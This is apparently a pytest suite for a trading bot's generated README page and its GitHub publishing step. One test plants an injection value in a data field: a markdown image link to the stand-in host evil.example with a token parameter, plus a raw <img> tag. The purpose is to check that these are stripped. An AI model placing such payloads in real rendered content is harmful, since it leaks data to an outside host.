import json

import httpx
import pytest
import respx

from tradebot import db, evaluate, execution, feed, brain, ledger, page
from test_pipeline import world  # noqa: F401

API = "https://api.github.com/repos/HarryHYu/Trade-Bot"


def test_the_page_shows_what_is_held_and_why(world, monkeypatch):  # noqa: F811
    monkeypatch.setattr("tradebot.review._spy_change", lambda since: 0.0)
    empty = page.build()["README.md"]
    assert "Nothing right now." in empty and "None this week." in empty and "Not available" not in empty
    with db.session() as s:
        s.add(db.Item(source="steam", source_tier=1, external_id="1", title="XYZ game record", text="players 170k"))
    brain.triage_pending()
    evaluate.run()
    tid = brain.research_top()[0]
    execution.propose_for_thesis(tid)
    execution.execute_approved()
    execution.sync_fills()
    with db.session() as s:
        s.get(db.Thesis, tid).driver = "Record | players\n![x](https://evil.example/a?token=1) <img src=x> @someone"
        s.add(db.Thesis(ticker="XYZ", driver="an older look", mechanism="", direction="short", probability=0, expected_move_pct=5, horizon_days=10, tier="watch", opened_at=db.utcnow() - db.dt.timedelta(days=2)))
        s.add(db.Thesis(ticker="QQQQ", driver="no numbers", mechanism="", direction="short", probability=0, expected_move_pct=5, horizon_days=10, tier="watch"))
    ledger.reject("ABC", "short", "sonnet", "too thin | really", "a rumour")
    text = page.build()["README.md"]
    row = next(x for x in text.splitlines() if x.startswith("| XYZ | rises") and "Record" in x)
    assert row.count(" | ") == 7 and "evil" not in text and "<img" not in text.replace("\\<", "") and "@someone" not in text
    assert "an older look" not in text and "| QQQQ | falls | not given | watching |" in text
    assert "| ABC |" in text and "too thin \\| really" in text and "Not available" not in text


def test_what_was_judged_here_shows_without_asking_for_prices(world, monkeypatch):  # noqa: F811
    asked = []
    monkeypatch.setattr(ledger, "history", lambda *a, **k: asked.append(a) or 1 / 0)
    J = lambda signal, verdict, **k: dict(verdict=verdict, signal=signal, cause="driver", notes="n", judged="2026-12-24", actual_driver="the port reopened | for real") | k
    row = lambda i, t, stance, j=None, **k: dict(id=i, ticker=t, flagged="2026-12-20", stance=stance, idea="ships wait", source="sonnet", benchmark="SPY", ref=1.0) | ({"judgement": j} if j else {}) | k
    ledger.save("leads", [row("L1", "AAA", "watch_long"), row("L2", "BBB", "watch_short", J("failed", "lucky")), row("L3", "CCC", "rejected", J("played_out", "right_reason")),
                          row("L4", "DDD", "watch_short", J("unclear", "unrelated")), row("L5", "EEE", "short", J("played_out", "signal_missed"))])
    ledger._judgements_file().write_text(json.dumps({"L1|AAA|2026-12-20": J("played_out", "right_reason") | {"ticker": "AAA", "flagged": "2026-12-20"}}))
    text = page.build()["README.md"]
    assert "**2 of 4 (50%)**" in text and "Ideas we kept: 1 of 3 (33%)" in text and "threw away: 1 of 1 (100%)" in text and "Another 1 cannot" in text
    assert "| 12-20 | AAA | ships wait | yes | - | the port reopened \\| for real |" in text and "| CCC |" not in text.split("Were our reasons right?")[1] and not asked


def test_a_broken_part_leaves_the_rest(world, monkeypatch):  # noqa: F811
    monkeypatch.setattr(page, "PARTS", (("A", lambda: 1 / 0), ("B", lambda: ["fine"])))
    assert "Not available right now." in page.build()["README.md"] and "fine" in page.build()["README.md"]


@respx.mock
def test_only_the_page_is_written_without_a_past(monkeypatch):
    from tradebot.config import get_settings
    monkeypatch.setattr(get_settings(), "github_feed_token", "ghp_test")
    with pytest.raises(ValueError):
        feed.push({"a": "b"}, "m", "desk-raw", "raw", fresh=True)
    respx.get(f"{API}/git/ref/heads/desk-page").mock(return_value=httpx.Response(200, json={"object": {"sha": "old"}}))
    tree = respx.post(f"{API}/git/trees").mock(return_value=httpx.Response(201, json={"sha": "t1"}))
    commit = respx.post(f"{API}/git/commits").mock(return_value=httpx.Response(201, json={"sha": "c1"}))
    ref = respx.patch(f"{API}/git/refs/heads/desk-page").mock(return_value=httpx.Response(200, json={}))
    assert feed.push({"README.md": "hi"}, "m", page.BRANCH, "", fresh=True) == "c1"
    sent = [json.loads(x.calls[0].request.content) for x in (tree, commit, ref)]
    assert sent[0]["tree"][0]["path"] == "README.md" and "base_tree" not in sent[0] and sent[1]["parents"] == [] and sent[2] == {"sha": "c1", "force": True}
    respx.get(f"{API}/git/ref/heads/desk-raw").mock(return_value=httpx.Response(502))
    with pytest.raises(httpx.HTTPStatusError):          # not "the branch is gone, start it anew"
        feed.push({"status.json": "{}"}, "m", "desk-raw", "raw")
